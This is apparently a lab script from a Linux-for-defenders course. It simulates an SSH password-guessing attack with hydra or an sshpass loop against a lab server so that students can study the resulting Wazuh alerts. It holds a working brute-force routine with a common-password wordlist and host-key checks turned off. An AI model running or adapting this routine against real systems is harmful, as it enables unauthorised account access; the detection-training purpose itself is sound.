#!/usr/bin/env bash
# BASE-02 : Linux for defenders
# LAB-ONLY SSH password guessing simulation (ATT&CK T1110.001), run from the isolated attacker host.
#
# Where : attacker host 10.10.99.5 (any Linux with hydra or sshpass; Kali has both), as a normal user.
# Target: SRV-LNX01 (10.10.10.30) in the lab you own. Never point this at any other system.
#
# What it does:
#   1. A few attempts with usernames that do not exist on the target (admin, oracle, test, ubuntu1).
#      This produces "Invalid user ..." lines (Wazuh 5710, then 5712 after 8 in 120 s from one IP).
#   2. Password guessing against the real account "deploy" with a short wordlist whose last entry is the
#      deliberately weak lab password. This produces "Failed password for deploy" (Wazuh 5760, then 5763)
#      and finally "Accepted password for deploy" (5715, and 40112 if it is close enough to the failures).
#
# Usage:
#   bash BASE-02-ssh-bruteforce-sim.sh [--target 10.10.10.30] [--user deploy] [--password 'Winter2025!']
#
# Tested with hydra v9.5 and sshpass 1.09 (Ubuntu 24.04 packages) in Dec 2026.

set -u
TARGET=10.10.10.30
USER_REAL=deploy
LAB_PASSWORD='Winter2025!'

while [ $# -gt 0 ]; do
    case "$1" in
        --target)   TARGET="${2:?}"; shift ;;
        --user)     USER_REAL="${2:?}"; shift ;;
        --password) LAB_PASSWORD="${2:?}"; shift ;;
        -h|--help)  sed -n '2,20p' "$0"; exit 0 ;;
        *) echo "unknown option $1" >&2; exit 1 ;;
    esac
    shift
done

case "$TARGET" in
    10.10.10.*) ;;
    *) echo "refusing: target $TARGET is not in the lab server segment 10.10.10.0/24" >&2; exit 1 ;;
esac

WORK=$(mktemp -d)
trap 'rm -rf "$WORK"' EXIT

printf '%s\n' admin oracle test ubuntu1 > "$WORK/users-invalid.txt"
printf '%s\n' 123456 password qwerty 12345678 admin123 letmein deploy deploy123 deploy2025 \
              'P@ssw0rd' 'Passw0rd!' 'Welcome1' 'Welcome2025!' 'Spring2025!' 'Summer2025!' 'Autumn2025!' \
              "$LAB_PASSWORD" > "$WORK/passwords.txt"
printf '%s\n' 123456 password admin > "$WORK/passwords-short.txt"

SSH_OPTS='-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PreferredAuthentications=password -o PubkeyAuthentication=no -o ConnectTimeout=5'

if command -v hydra >/dev/null 2>&1; then
    echo "[*] phase 1: invalid usernames (hydra, 2 tasks)"
    hydra -L "$WORK/users-invalid.txt" -P "$WORK/passwords-short.txt" -t 2 -I "ssh://$TARGET" || true
    echo "[*] phase 2: password guessing for $USER_REAL (hydra, 4 tasks, stop at first hit)"
    hydra -l "$USER_REAL" -P "$WORK/passwords.txt" -t 4 -f -I "ssh://$TARGET" || true
elif command -v sshpass >/dev/null 2>&1; then
    echo "[*] hydra not found, using an sshpass loop"
    while read -r u; do
        while read -r p; do
            # shellcheck disable=SC2086
            sshpass -p "$p" ssh $SSH_OPTS "$u@$TARGET" true 2>/dev/null
        done < "$WORK/passwords-short.txt"
    done < "$WORK/users-invalid.txt"
    while read -r p; do
        # shellcheck disable=SC2086
        if sshpass -p "$p" ssh $SSH_OPTS "$USER_REAL@$TARGET" true 2>/dev/null; then
            echo "[+] valid password found for $USER_REAL"
            break
        fi
    done < "$WORK/passwords.txt"
else
    echo "install hydra or sshpass on the attacker host first" >&2
    exit 1
fi
echo "[*] done. Now read the logs on SRV-LNX01 (chapter BASE-02, section 3.4)."
